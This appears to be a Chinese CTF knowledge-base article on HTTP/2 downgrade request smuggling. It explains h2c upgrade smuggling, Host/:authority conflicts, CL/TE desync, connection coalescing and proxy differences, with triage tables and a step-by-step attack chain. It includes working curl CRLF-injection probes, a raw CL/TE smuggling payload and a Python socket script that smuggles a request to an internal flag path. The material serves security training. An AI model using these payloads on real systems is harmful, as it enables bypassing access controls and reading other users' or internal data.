---
title: CTF Web - HTTP/2 降级与请求走私
categories:
  - web
topics:
  - HTTP/2
  - 请求走私
  - h2c
  - CRLF 注入
  - 连接合并
  - HPACK
signals:
  - HTTP/2
  - 反向代理
  - Transfer-Encoding
  - 走私
  - h2c
load_when: 题目是 HTTP/2 前端 + HTTP/1.1 后端，或需要绕过代理访问内部接口/走私请求。
---

# CTF Web - HTTP/2 降级与请求走私

> **适用版本**: Nginx 1.25+/Envoy 1.28+/HAProxy 2.8+/CDN 前端 + HTTP/1.1 后端 + h2c 升级
> **最后更新**: 2026-12-14
> **覆盖**: H2→H1 降级重建、伪头与 Host 冲突、CL/TE 与重复 CL、h2c 升级走私、连接合并、HPACK 动态表、前端实现差异
> **参考**: RFC 9113、PortSwigger 请求走私、h2csmuggler、Bishopfox 2026 HTTP/2 研究
> **边界**: 本文只写「H2 前端如何被降级成 H1 并因此产生走私」；帧层/流层滥用（RST_STREAM 洪水、HPACK 解压配额、CONTINUATION 风暴）见 `knowledge/web-http2-stream-layer.md`，trailer 解释漂移见 `knowledge/web-http-trailer-desync.md`，纯 H1 的 CL/TE 经典走私见 `knowledge/web-request-smuggling-classic.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 响应行是 `HTTP/2 200`，但响应头里出现 `Connection: keep-alive`、`Transfer-Encoding` 或裸 `Server: nginx/1.x`——说明**前端说 H2、后端说 H1**，中间必有一次协议翻译。
- `via:`、`x-cache:`、`cf-ray:`、`akamai-grn:` 等 CDN 头存在，且响应有 `alt-svc: h3`：说明最外层是 CDN，题目里的「绕过」几乎一定发生在 CDN→源站这一段。
- 题目描述出现 desync / smuggle / internal / admin / preview / cache 等词，且给了一个只能从前端访问的路径。
- 可注入点通常是：反射型 header（`X-Forwarded-For`、`User-Agent`、`X-Request-Id`）、路径/查询、上传文件名（会进 `Content-Disposition`）。

### 5 分钟检查清单

```bash
# 1. 确认前端协议与后端痕迹
curl -sk --http2 -D- https://target/ -o /dev/null
curl -sk --http2-prior-knowledge -D- https://target/ -o /dev/null

# 2. 试探 h2c（明文升级）
curl -s --http2-prior-knowledge http://target/ -D- -o /dev/null

# 3. 注入裸 CRLF，看是否被 400 或原样进入后端
curl -sk --http2 https://target/ -H $'X-Test: a\r\nX-Injected: 1' -D- -o /dev/null

# 4. 观察连接复用：同一 TCP 连接上两个请求是否被同一后端处理
curl -sk --http2 --trace-ascii - https://target/ -o /dev/null
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `server: nginx` + H2 响应 | Nginx 前端，很可能 terminate TLS 后以 H1 回源 |
| H2 响应里出现 `connection: keep-alive` | 后端确实是 H1，且代理把后端头原样回传 |
| `400 Bad Request` 对 `\r\n` | 前端做了 header 校验，走私要换信道（path/伪头/编码） |
| h2c 升级返回 `101 Switching Protocols` | 后端支持明文 H2，可绕过只针对 H1 的 ACL |
| 同一连接第二个请求的响应头与第一个不同 | 连接被复用到不同 vhost，存在合并/串号风险 |
| `421 Misdirected Request` | 代理实现了 RFC 9110 的合并保护，跨 authority 复用被拒 |

`**为什么这么排**`：这张表按「从响应能直接读到的事实」排序，而不是按攻击手法排序。第一行 `server` 头是最省事的指纹，但它只说明 TLS 终结者，不说明回源协议；第二行「H2 响应里出现 H1 专属头」才真正证明后端是 H1，因为 RFC 9113 要求代理过滤 `Connection`/`Transfer-Encoding`/`Keep-Alive`，出现即意味着「代理把后端头原样回传」；第三、四行是**信道探测**，`\r\n` 被 400 说明 header 面被封，h2c 返 101 说明升级面还开着；最后两行是「结果判读」，连接复用与 421 只在已经能发第二个请求之后才有意义。做题时按行往下走，每一行只回答一个问题，避免一开始就在 CL/TE 上乱试。

### 实现指纹的判定顺序

判定顺序决定后面所有测试的走向，按四层依次确认，不要跳层：

1. **最外层是谁**：`server`、`via`、`x-cache`、`cf-ray`、`akamai-grn`、`alt-svc` 决定 CDN 是否在链路里。有 CDN 时，CDN→源站这一段往往是 H1，题目真正的缝隙在「CDN 怎么重建请求」，而不是「源站怎么解析 H2」。
2. **前端是否终结 H2**：`curl --http2` 协商成功且响应行是 `HTTP/2`，说明 TLS 段是 H2；再试 `--http2-prior-knowledge`（明文 h2c），返回 `101` 或直接回 H2 帧才说明明文 H2 被接受。
3. **回源协议**：响应里若出现 `connection:`、`transfer-encoding:`、`keep-alive:` 这类 H2 禁止的头，基本可断定后端是 H1，且代理把后端头原样回传；反之，只有 H2 特性头则可能是端到端 H2，走私面转向帧层。
4. **重建实现**：注入 `:authority` 与 `Host` 冲突、路径里的空格/`#`、重复 `content-length`，看谁被保留。三家实现的默认行为差异很大，见下一节的核心矩阵。

| 指纹 | 指向 | 后续优先测什么 |
| --- | --- | --- |
| `server: nginx` + H2 + `connection: keep-alive` | Nginx 终结 TLS，H1 回源 | `:path` 拼接、`X-Accel-Redirect`、`proxy_pass` 的 URI 归一化 |
| `server: envoy` + `x-envoy-*` 头 | Envoy 前端 | `:authority`/`Host` 冲突、`x-forwarded-*` 覆盖、`max_request_headers_kb` |
| `server: haproxy` + `x-` 头 | HAProxy | H2→H1 的 `:path` 重写、`http-use-htx` 差异 |
| `alt-svc: h3` + `cf-ray` | Cloudflare 边缘 | CDN 到源站的 H1 重建、缓存键、`Upgrade` 是否被剥 |
| 响应行 `HTTP/1.1` 但请求用 H2 | 中间有 TLS 终结 + H1 上游 | 直接测 CL/TE 与 h2c |

这五行的顺序对应「从外到内」的排查路径：先确定边缘是谁，再确定边缘到源站的协议，最后才谈实现细节。跳过第三行直接测 `:authority` 冲突，很容易把「CDN 已经改写 Host」误判成「源站取错 Host」，结论会完全反过来。

## 核心知识点

### 1. H2 → H1 降级与请求行重建

降级的本质是**一次无损转换的错觉**：H2 用伪头（`:method`/`:scheme`/`:authority`/`:path`）表达请求行和 Host，H1 只有一行 `METHOD SP target SP HTTP/1.1` 加若干头。代理必须做三件事：拼请求行、生成 `Host`、把头字段序列化。三件事里任何一步用「字符串拼接 + 原样透传」，就会把用户可控内容变成结构。

| 转换对象 | 规范要求 | 常见实现偏差 | 走私后果 |
| --- | --- | --- | --- |
| `:method` | 大写、仅 token 字符 | 有的代理不校验大小写/字符集 | 伪装成 `GET`/`POST` 的变体，绕过方法白名单 |
| `:path` | 必须以 `/` 开头（CONNECT 例外），含 query | 直接拼进请求行，不转义空格与 `?` | 路径里塞空格 → 后端把后缀当协议版本 |
| `:scheme` | `http`/`https` | 忽略或写死 | 影响后端重定向与 cookie 域判定 |
| `:authority` | 主机名（可含端口），与 `Host` 语义等同 | 优先用 `Host`，或两者都转发 | Host 混淆，打到错误 vhost |
| `Host`（H1 头） | 与 `:authority` 冲突时应被忽略 | 两个都写进后端请求 | 后端取第一个/最后一个的差异 → 走私 |
| 头名 | 必须小写 | 原样保留大写 | `Transfer-Encoding`/`transfer-encoding` 大小写绕过过滤 |

关键判断是**谁在拼请求行**。Nginx 作为前端时用 `ngx_http_proxy_module` 拼 `$request_uri`；Envoy 用 `:path` 重建；HAProxy 在 `mode http` 下重写。三者对空格、`?`、`#` 的处理不同：`#` 在 H2 `:path` 中本应被百分号编码，若代理直接拼接，后端会把 `#` 之后当 fragment 丢弃，造成**前后端看到的路径长度不同**——这正是 cache 投毒与 ACL 绕过常用的长度差。

做题时先回答一个问题：**我注入的内容最终落在请求行的哪一段**。落在 `:path` 的，重点测空格与编码；落在 header 值的，重点测 `\r\n` 与折叠；落在 `:authority` 的，重点测它和 `Host` 谁生效（见下一节）。

### 2. 伪头与 Host/:authority 冲突

RFC 9113 §8.3.1 的口径是：客户端直接发 H2 时 SHOULD 用 `:authority`，不要发 `Host`；代理把 H2 转 H1 时 MUST 在缺失 `Host` 的情况下用 `:authority` 补一个。规范没有强制「两者都存在时以谁为准」，于是各实现各行其是，这正是走私缝隙。

| 实现 | 两者都在时的行为 | 可观测判据 |
| --- | --- | --- |
| Nginx（`proxy_set_header Host $host`） | 用 `$host`（来自请求行/`:authority`），并**丢弃**客户端 `Host` | 后端只看到一个 Host，值等于 URL 里的主机 |
| Envoy | `:authority` 映射成 `Host`，原 `Host` 若存在则保留为第二个头 | 后端收到两个 `Host` 行，顺序与客户端发送顺序一致 |
| HAProxy 2.x | 默认保留客户端 `Host`，`:authority` 仅用于路由 | 后端 Host 可能与 SNI/路由主机不一致 |
| Node `http` 后端 | `headers.host` 取**第一个** `Host` 头 | 第一个 Host 决定路由 |
| Go `net/http` 后端 | `r.Host` 取 `req.Host`（H1 解析时取最后一个 `Host`） | 最后一个 Host 生效 |
| Gunicorn/WSGI | `HTTP_HOST` 来自第一个 `Host` | 老代码常拿它拼绝对 URL |

利用路径有三条：

1. **Host 走私**：客户端发 `:authority: a.com` + `Host: b.com`，前端按 a.com 路由到源站，后端按 b.com 处理（或反之），打到另一个租户或内部服务。
2. **绝对 URL 生成投毒**：后端用 `Host` 拼密码重置链接、`absolute_redirect`、`Content-Location`，攻击者控制 Host 就能把令牌导向自己的域。
3. **缓存键错位**：CDN 用 `:authority` 做缓存键、源站用 `Host` 组装页面，同一 URL 缓存出两种内容。

验证时别只看响应码，要找一个**会回显主机名的地方**：`/redirect?next=/`、密码重置邮件、`<base href>`、`Set-Cookie: domain=`。看到回显再判定谁生效，比猜实现靠谱。

### 3. CL/TE 与重复 Content-Length

HTTP/2 里 `Transfer-Encoding` 是**禁止**的（RFC 9113 §8.2.2），`Connection`、`Keep-Alive`、`Proxy-Connection`、`Upgrade` 同样禁止；收到即视为 malformed，应回 `PROTOCOL_ERROR`。但降级代理往往会在回源时**自己补上** `Transfer-Encoding: chunked`（因为 H2 的 DATA 帧没有长度语义），这就给了攻击面：前端守 H2 规则，后端看到的是「代理生成的 TE + 攻击者塞进来的 CL」。

| 组合 | 前端行为 | 后端行为 | 结果 |
| --- | --- | --- | --- |
| 只有 `Content-Length` | 正常 | 按 CL 读 | 无走私 |
| 代理补 `TE: chunked` + 原 CL | Nginx 会去掉 CL 或拒绝 | 按 TE 读，CL 被忽略 | 多余字节成为下一请求 |
| 重复 `Content-Length: 5` / `: 6` | RFC 要求 400 | 有的实现取第一个、有的取最后一个 | 前后端长度不一致 |
| `Content-Length: 5, 5`（合并形式） | 多数 400 | 少数按逗号切分取末值 | 长度差 |
| 重复但值相同 | 允许 | 允许 | 无走私，但可用于探测实现 |

H2 中「重复 CL」的报错点也有差异：Envoy 在解码阶段就 `400`；Nginx 1.25 起对 H2 请求同时出现 CL 与 TE 直接 `400`；一些 Go 反代把重复 CL 折叠成最后一个值。做题时用**时间差与响应归属**判断而不是响应码：发一个 `CL: 0` 后接完整请求，若下一个正常请求拿到本应属于它的响应，走私成立。

还有一个常被忽略的点：H2 的 `content-length` 是**声明值**，DATA 帧实际长度可以不等于它。代理若信任声明值做缓冲，就会把超出部分留在连接里；这正是 CL.0 在 H2 上的等价形态，详见 `knowledge/web-client-side-desync.md`。

判定顺序建议固定成三步，避免在 CL/TE 上反复试错：第一步只发 `CL: 0` 的 POST、body 里塞第二个请求，看后端是否在下一个响应里吐出它；第二步把 `CL` 改成比实际 body 大 1 字节，观察是否出现 `408`/超时（说明后端在等剩余字节，长度语义按 CL）；第三步才引入 `Transfer-Encoding`，并且只在「前端自补 TE」的链路上试。三步的顺序不能颠倒，因为一旦混入 TE，前后端的长度语义就同时被两种规则约束，观测结果无法归因。

重复但**值相同**的 `Content-Length` 不是走私手段，却是很好的实现指纹：Envoy 与 Nginx 1.25+ 直接 `400`，HAProxy 折叠成一个，Go 反代取最后一个。先发一对相同值，再发一对不同值，两次响应码的差异就能定位实现，比为每种代理猜参数快得多。

### 4. h2c 升级走私

h2c 是明文 HTTP/2，通过 H1 的 `Upgrade: h2c` 加 `HTTP2-Settings` 头协商。`HTTP2-Settings` 的值是 SETTINGS 帧载荷的 **base64url 无填充**编码，例如 `AAMAAABkAAQAAP__` 解出来是 `SETTINGS_MAX_CONCURRENT_STREAMS=100`、`SETTINGS_INITIAL_WINDOW_SIZE=65535`。服务端同意时返回 `101 Switching Protocols`，随后双方按 H2 通信。

走私的关键在于**前端只校验第一个 H1 请求**。攻击链：

1. 发送一个带 `Upgrade: h2c` 的请求，让前端把它当普通请求放行；
2. 前端把 `Upgrade`、`Connection`、`HTTP2-Settings` 原样转给后端（很多反代默认透传 `Upgrade` 以支持 WebSocket）；
3. 后端回 `101`；此时 TCP 连接进入 H2 模式，前端却仍以为是 H1；
4. 攻击者在同一连接上发 H2 帧，绕过前端所有 H1 规则（路径 ACL、WAF 正则、方法白名单）。

判定要分清三种响应：

- `101` + 后续 H2 帧可交互 → 升级成功，走私可用；
- `403`/`400` 且响应体是前端页面 → 前端直接拒了 `Upgrade`，换 `Connection: Upgrade, HTTP2-Settings` 大小写或分段写法再试；
- `200` 但响应像后端 → 后端忽略了 Upgrade，只能走别的降级面。

`h2csmuggler` 的判定逻辑值得记住：它先发升级请求，若得到 `101` 则认为可走私；若被 `403`，它会检查这个 403 是不是**后端**返回的（通过响应头特征），因为「后端拒绝路径」和「前端拒绝协议」是两件事——前者说明升级已经穿透，只是目标路径不对，换成 `/` 或已知存在的路径即可。

后端要求客户端证书（mTLS）时，h2c 分支基本走不通：`101` 之后的首个 SETTINGS 帧需要证书上下文，没有就会 RST。这时回到 H1 的 CL/TE 或 Host 面。

另一个常见误判是「nginx 开了 `http2` 就能 h2c」。`http2` 指令只影响**客户端到 Nginx** 这一段（ALPN 或升级），Nginx 到 upstream 默认仍是 H1：`proxy_http_version` 只接受 `1.0`/`1.1`，想走 H2 明文回源只能用 `grpc_pass`，或者换成 Envoy/HAProxy 这类显式支持 H2 upstream 的代理。因此「h2c 升级走私」真正打的是**前端没有剥掉 `Upgrade`**，而不是「后端支持 H2」——这两个条件是独立的，做题时必须分别验证：先看 `curl --http2-prior-knowledge http://target/` 是否 `101`（后端支持），再看带 `Upgrade` 的请求穿过前端后响应是否还是 `101`（前端没剥）。

### 5. 连接合并与 421

连接合并（connection coalescing）是 H2 的合法优化：同一 IP、且证书对两个主机名都有效（SAN 覆盖）时，客户端可以把 `a.example.com` 和 `b.example.com` 的请求复用到一条连接上。RFC 9113 §9.1.1 允许这么做，RFC 9110 §15.5.20 给了服务端一个逃生口：如果请求的 authority 与连接建立时的 authority 不匹配且服务端不愿处理，回 `421 Misdirected Request`。

对攻击者有意义的是**服务端没实现 421** 的情况：

| 条件 | 结果 |
| --- | --- |
| 同 IP + 证书覆盖两域 + 无 421 | 请求被路由到错误的 vhost，可能读到另一租户内容 |
| 同 IP + 证书只覆盖一域 | 客户端不会复用，无法触发 |
| 有 421 但客户端自动重试 | 重试会新建连接，利用失败 |
| CDN 共享回源 IP | 内部多租户串号，常见于 SaaS 平台 |

CTF 里的典型形态：题目给两个域名（`a.ctf.local`、`b.ctf.local`），只有 `a` 有 flag，`b` 是公开站。证书是自签且 SAN 含两者；用 `curl --resolve` 把两个域指到同一 IP，用 `--http2` 在同一连接上先请求 `b` 再请求 `a` 的内部路径，看是否被 vhost 混淆。判定命令：

```bash
curl -sk --http2 --resolve a.ctf.local:443:10.0.0.5 \
  --resolve b.ctf.local:443:10.0.0.5 https://b.ctf.local/ -o /dev/null
# 若同一连接上第二个请求返回 421，说明有保护；返回 200 + a 的内容说明串号
```

还有一条变体是 **DNS rebinding + 合并**：先让域名解析到攻击者 IP 完成 TLS 握手，再切回内网 IP，利用已建立的连接访问内网 authority。防御方靠 421 与证书校验；攻击方靠「证书 SAN 里恰好有内网域名」这种配置错误。

CTF 里最常见的合并配置错误不是证书，而是**共享回源**：CDN 上几十个租户指向同一组 origin IP，origin 只按 `Host` 分流。此时客户端根本不需要证书覆盖两个域——它只需要一个能连上 CDN 的域名，然后把 `:authority` 改成受害者域名；CDN 若按 `Host` 回源而不校验租户归属，请求就会落到受害者 origin。判定方式是在响应里找租户特征（独立的 `Set-Cookie` 名、静态资源路径前缀、`x-served-by` 后的节点号），不要把 200 当成功。

### 6. HPACK 动态表与头大小限制

HPACK 用静态表（61 项）+ 动态表压缩头。动态表大小由 `SETTINGS_HEADER_TABLE_SIZE` 控制，默认 4096 字节；编码器每插入一个头就可能驱逐旧项。这条机制有三个可玩点：

1. **动态表污染**：先发一批大 header 把动态表塞满并驱逐常用项，后续请求的压缩率骤降，放大后端解析成本；或者反过来，让特定 header 落在表索引里，使后端把它当成「已知」而跳过校验。
2. **索引猜测**：动态表是**按连接**维护的，同一连接上的后续请求可以引用前一个请求写入的表项。若前端与后端共用一张表而校验只做在编码侧，就可能出现「解码出的头」与「校验时的头」不一致。
3. **HPACK bomb**：大量零长度 header（`x: ` 重复几千次）在压缩后极小、解压后极大，触发内存/CPU 放大（CVE-2019-9516 一类）。CTF 里不会真打 DoS，但可以用它测「前端有没有 header 数量上限」。

各层的大小限制并不一致，这是走私的物理基础：

| 层 | 配置项 | 默认值 | 超限行为 |
| --- | --- | --- | --- |
| Nginx | `large_client_header_buffers` | `4 8k` | `414 Request-URI Too Large` 或 `400` |
| Nginx | `http2_max_field_size`（旧）/ `large_client_header_buffers`（新） | 4k | 截断或 431 |
| Envoy | `max_request_headers_kb` | 60 | `431`，可配到 8192 |
| Envoy | `max_request_headers_count` | 100 | `431` |
| HAProxy | `tune.maxrewrite` | 1024 | 缓冲不足时 400 |
| Go `net/http` | `MaxHeaderBytes` | 1 MB | `431` |

前端限制小、后端限制大时，超出前端限制的头会被前端丢弃或截断，而后端看到的是**截断后的请求**——如果截断点落在某个 header 中间，后端可能把它解析成两个头。这类「截断型走私」比 CL/TE 更隐蔽，判定方式是逐步加长某个头，观察后端行为在哪个长度发生跳变。

### 7. 前端实现差异矩阵

同一份恶意请求打到不同前端，结果可能完全相反，所以 CTF 里第一步永远是**指纹**。下表按「对 H2→H1 的严谨程度」排序：越靠上越容易拒绝畸形请求，越靠下越容易走私。

| 组件 | 对裸 CRLF | 对重复 CL | 对 Upgrade | 回源 TE 策略 | 结论 |
| --- | --- | --- | --- | --- | --- |
| Envoy 1.28+ | 拒绝（解码期 400） | 拒绝 | 透传（可关） | 按配置 `use_downstream_protocol` | 严谨，走私点少 |
| Nginx 1.25+ | 拒绝 | 拒绝 | 可透传 | 自己补 `TE: chunked` | 中，注意 TE/CL 组合 |
| HAProxy 2.8 | 视 `option httpchk` 与 `http-use-htx` 而定 | 部分折叠 | 透传 | 保留原 TE | 版本差异大，必测 |
| Apache 2.4 (mod_proxy_http2) | 较严 | 取末值 | 透传 | 视 `ProxyPass` 参数 | 中 |
| Gunicorn 21+ | 宽松 | 取第一个 | 忽略 | 不补 TE | 易走私 |
| Node `http` 反代 | 宽松 | 取第一个 | 视实现 | 不补 TE | 易走私 |
| Go `httputil.ReverseProxy` | 宽松（可配） | 取最后 | 透传 `Upgrade` | 不补 TE | 易走私 |

`**为什么这么排**`：排序维度是「转换时是否做结构校验」，而不是「是否流行」。Envoy 把 H2→H1 的转换放在独立的 decoder 里，畸形请求在进入路由前就被拒；Nginx 在老版本上把 H1 解析和 H2 转换混在一起，`TE` 是它自己补的，所以 CL/TE 组合反而要看它补的顺序；Gunicorn/Node/Go 的反代实现通常只做「头拷贝」，没有协议状态机，因此对重复 CL、`Upgrade` 的处理完全取决于几行代码。相邻两行的差别往往就是一个参数：HAProxy 的 `http-use-htx` 开关会直接改变它是否按 HTX 模型重建请求，从而改变重复 CL 的归宿。做题时先按指纹表定位到行，再只测这一行对应的三个点，比无脑 fuzz 快一个数量级。

### 8. 时效性：当前版本窗口与失效分层

- **RFC 9113（2022-06，取代 RFC 7540）**：把 `:authority` 与 `Host` 的关系写成「客户端 SHOULD 用 `:authority`、不发 `Host`；代理转 H1 时 MUST 补 Host」，但没有规定两者同时存在时谁优先。这条「规范留白」是本节所有走私面的根，2026 年仍未修补。
- **Nginx 1.25.0（2023-05）**：H2 实现重写，`http2_max_field_size`/`http2_max_header_size` 废弃，改用 `large_client_header_buffers`；1.25.3（2023-10）修 CVE-2023-44487（Rapid Reset）；1.25.5 与 1.27.0（2024-04）修 CVE-2024-27316（CONTINUATION 洪水），之后对「连续 CONTINUATION 帧」的限制更严，靠帧层拖死连接的路子基本失效。**失效结论**：1.25.5+ 不再能靠「超长头 + 连续帧」做资源型绕过，但 CL/TE 组合与 `:path` 拼接问题仍在。
- **Nginx 回源协议**：`proxy_http_version` 一直只接受 `1.0`/`1.1`，没有「H2 回源」开关；H2 明文回源只能用 `grpc_pass`。所以「Nginx 前端把 H2 转成 H2 回源」是不存在的，市面上讲「Nginx H2 回源走私」的文章大多把 `grpc_pass` 与 `proxy_pass` 混为一谈。
- **Envoy 1.27–1.31（2023-07 – 2024-07）**：`max_request_headers_kb` 默认 60、`max_request_headers_count` 默认 100；1.27.1 修 Rapid Reset；1.30 起 H2 解码器对 `TE`（除 `trailers`）与重复 `Content-Length` 直接判 malformed。**失效结论**：Envoy 作为前端时，重复 CL 与 H2 内嵌 TE 已不可用，剩余面是 `:authority`/`Host` 冲突与超大 header 截断。
- **HAProxy 2.8（2023-05）与 3.0（2024-05）**：2.8 完全切到 HTX 内部模型，H2→H1 的重复 CL 折叠行为随 `http-use-htx` 变化；3.0 移除旧 H2 解析器，`h2` 只保留一条实现路径。**失效结论**：2.8 之前「按最后一个 CL 折叠」的利用在 3.0 上要重测。
- **Go 1.22（2024-02）**：`net/http` 对 H2 请求的 `r.Host` 取 `:authority`，`httputil.ReverseProxy` 新增 `Rewrite` 钩子，默认 `X-Forwarded-*` 行为收紧（`X-Forwarded-For` 仍会追加）。**失效结论**：依赖「Go 反代取最后一个 Host」的老 payload 在 1.22+ 上要改成 `:authority` 路线。
- **CDN 侧（2023–2026）**：Cloudflare、Akamai、Fastly 普遍禁用 h2c 升级并剥离 `Upgrade`/`Connection`；AWS ALB 不支持 h2c，只支持 TLS 上的 H2。**失效结论**：`h2csmuggler` 类打法只在「自建前端 + 显式透传 Upgrade」时有效，遇到 CDN 直接放弃。
- **HTTP/2 Rapid Reset（CVE-2023-44487，2023-10 披露）**：全行业在 2023-10 集中打补丁，`MAX_CONCURRENT_STREAMS` 与 RST 速率限制普遍收紧，靠「大量开流再立刻 RST」制造竞态的老方法在 2024 年后基本不可行。
- **2024–2026 研究重心**：从「协议帧层」转向「实现差异」——PortSwigger 的 HTTP/2 request tunnelling（2023）与后续 CL.0/H2 变体把注意力放在代理如何重建请求行；BishopFox 2026 年的前端差异研究进一步说明，同一份畸形请求在 Envoy/Nginx/HAProxy 上的结果可以完全相反。
- **已失效的旧结论**：①「h2c 升级通杀」——CDN/ALB 已剥 Upgrade；②「H2 里塞 `Transfer-Encoding` 走私」——RFC 9113 禁止且主流实现直接 400；③「重复 `Content-Length` 取末值」——Envoy 与 Nginx 1.25+ 直接拒；④「421 很少见」——CDN 默认开合并保护，串号成功率显著下降。
- **当前 CTF 主流**：自建 Nginx 1.24/1.25 或 Envoy 1.28 前端 + Gunicorn/Node/Go 后端，或「CDN 边缘 → 源站」两跳。考点从「背协议」变成「先指纹、再按实现差异选一个面」，这也解释了为什么本节的判定顺序比 payload 更重要。
- **版本判据**：`server` 头、`curl --http2` 的协商结果、`x-envoy-*` 头是否存在、`alt-svc` 的值、错误页 HTML 的模板特征；能读到 `nginx -v` 或 `/server-status` 时直接确认小版本。

## 攻击链与解题流程

### Step 1：确认协议链与前端实现

**前置条件**：拿到目标 URL；能发 H2 请求（curl ≥7.88 支持 `--http2`，或 Burp 2023+）。

**命令**：

```bash
curl -sk --http2 -D- https://target/ -o /dev/null | tr -d '\r' | head -20
curl -sk --http2-prior-knowledge -D- https://target/ -o /dev/null | head -5
whatweb -a 3 https://target/ 2>/dev/null | head
```

**预期输出**：看到 `HTTP/2 200` 且响应头含 `server: nginx/x`、`via: 1.1 varnish`、`x-cache: HIT` 之一，即可判定「H2 前端 + H1 后端」；`HTTP/2 200` 且只有 H2 特性头则可能是端到端 H2，走私面转向帧层（转 `knowledge/web-http2-stream-layer.md`）。

**失败分支**：

- 现象：curl 报 `HTTP/2 stream 1 was not closed cleanly` → 原因：前端不支持 h2 或 ALPN 未协商 → 下一步：改用 `--http1.1` 确认基线，再试 `--http2-prior-knowledge` 走明文。
- 现象：所有响应都是 `403` 且带 CDN 特征 → 原因：WAF 挡在协议层之前 → 下一步：先做 JS 挑战/换 UA，再回来测协议。

### Step 2：定位可注入的降级面

**前置条件**：确认存在降级；知道哪些输入会进后端请求。

**命令**：

```bash
# 依次注入常见反射点，看是否出现在响应或后端行为里
for h in X-Forwarded-For X-Request-Id User-Agent Referer; do
  curl -sk --http2 https://target/ -H "$h: ctf-$RANDOM" -D- -o /dev/null | grep -i "$h" && echo "reflect: $h"
done
```

**预期输出**：某个 header 的值原样出现在响应头、`<title>`、错误页堆栈或重定向 `Location` 中，说明它进入了后端渲染；只有它出现在响应里才算「可注入」，仅被接受不算。

**失败分支**：

- 现象：所有 header 都不反射 → 原因：后端不渲染这些头 → 下一步：改测路径（`/x/../admin`）、查询参数、上传文件名。
- 现象：反射但 `\r\n` 被过滤成空格 → 原因：前端做了 header 规范化 → 下一步：改测 `:path` 中的编码空格（`%20`、`+`）或超长 header 截断。

### Step 3：判定 CRLF 与头注入是否穿透

**前置条件**：找到至少一个反射点；前端对 `\r\n` 的处理未知。

**命令**：

```bash
# 裸 CRLF
curl -sk --http2 https://target/ -H $'X-Test: a\r\nX-Injected: 1' -D- -o /dev/null
# 编码变体
curl -sk --http2 https://target/ -H $'X-Test: a\\r\\nX-Injected: 1' -D- -o /dev/null
# 路径内 CRLF
curl -sk --http2 "https://target/%0d%0aX-Injected:%201" -D- -o /dev/null
```

**预期输出**：响应头出现 `X-Injected: 1`，或后端把注入内容当成新请求行（表现为响应错位、`400` 与正常响应交替）。只有「结构被拆开」才算成功，单纯回显不算。

**失败分支**：

- 现象：三种都 `400` → 原因：前端在解码层拒绝控制字符 → 下一步：改测 CL/TE 与重复 CL（Step 4），这两类不依赖 CRLF。
- 现象：编码变体被后端当字面量 → 原因：只在应用层解码，未进入协议解析 → 下一步：把注入点换到会进入请求行的位置（`Host`、绝对 URI）。

### Step 4：构造 CL/TE 或 h2c 走私

**前置条件**：已知前端是否补 `TE: chunked`、是否透传 `Upgrade`；有一条可复用的 TCP 连接（`--http2` 默认复用）。

**命令**：

```bash
# h2c 升级探测
curl -s --http2-prior-knowledge http://target/ -H 'Connection: Upgrade, HTTP2-Settings' \
  -H 'Upgrade: h2c' -H 'HTTP2-Settings: AAMAAABkAAQAAP__' -D- -o /dev/null

# 送一个声明长度小于实际内容的请求，再在同一连接上发正常请求
printf 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n' \
  | openssl s_client -quiet -alpn h2 -connect target:443 2>/dev/null | head -20
```

**预期输出**：h2c 返回 `101` 并随后可交互 → 升级走私可用；或第二个请求的响应实际属于第一个请求（响应体里出现 `/admin` 的内容）→ CL/TE 走私成立。

**失败分支**：

- 现象：h2c 返回 `403` 且响应头是前端风格 → 原因：前端拒了 `Upgrade` → 下一步：换 `Connection: upgrade` 小写、拆分 `HTTP2-Settings` 大小写，或放弃 h2c。
- 现象：CL/TE 请求得到 `400 Bad Request` 且带 `Server: nginx` → 原因：Nginx 1.25+ 在 H2 层直接拒 → 下一步：改用「前端 H2、源站 H1 且前端自补 TE」的路径，或测重复 CL。

### Step 5：利用与验证

**前置条件**：走私已成立；知道要访问的内部路径（`/admin`、`/internal/flag`）或要投毒的目标。

**命令**：

```bash
# 走私读内部接口
python3 - <<'PY'
import socket, ssl
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
s = ctx.wrap_socket(socket.create_connection(("target", 443)), server_hostname="target")
smuggle = (b"POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 4\r\n"
           b"Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n"
           b"GET /internal/flag HTTP/1.1\r\nHost: target\r\n\r\n")
s.sendall(smuggle); print(s.recv(65535).decode("latin-1"))
PY
```

**预期输出**：响应体里出现内部接口内容（flag、管理页 HTML、另一个用户的 Cookie）。若只拿到自己的响应，说明走私请求被后端丢弃或连接被关闭。

**失败分支**：

- 现象：只回一个响应且连接关闭 → 原因：后端按 CL 读完就关连接 → 下一步：把 CL 改大（让后端等更多字节），或用 `Connection: keep-alive` 强制复用。
- 现象：拿到的是缓存层响应（`x-cache: HIT`）→ 原因：请求被 CDN 缓存键命中 → 下一步：加随机查询参数破坏缓存键，或转而做缓存投毒。

## 常见变体与绕过

- **`\r\n` 被过滤**：改用裸 `\n`、`\r`、Unicode 行分隔符（`U+2028`）、超长 header 触发截断。
- **伪头顺序**：`:method` 放在 `:path` 之后，部分实现会拒绝或按出现顺序覆盖。
- **`TE: trailers`**：H2 允许 `TE: trailers`，用它探测前端是否只白名单这个值。
- **绝对 URI**：`GET http://internal/ HTTP/1.1`，绕过基于路径的 ACL。
- **`Connection: close`**：影响连接复用，用来区分「复用被拒」与「走私失败」。
- **重复 `Host`**：`:authority` + `Host` 同时给，观测后端取哪个。
- **`X-Forwarded-Host` 覆盖**：很多框架优先信它而非 `Host`。
- **`Content-Length: 0` + body**：CL.0 变体，前端忽略 body、后端按 chunked 读。
- **`Transfer-Encoding: chunked` 大小写/空格变体**：`Transfer-Encoding : chunked`、`Transfer-Encoding\t: chunked`。
- **HTTP/3 降级**：QUIC 前端回源 H1 时同样有转换面，且中间设备更少。
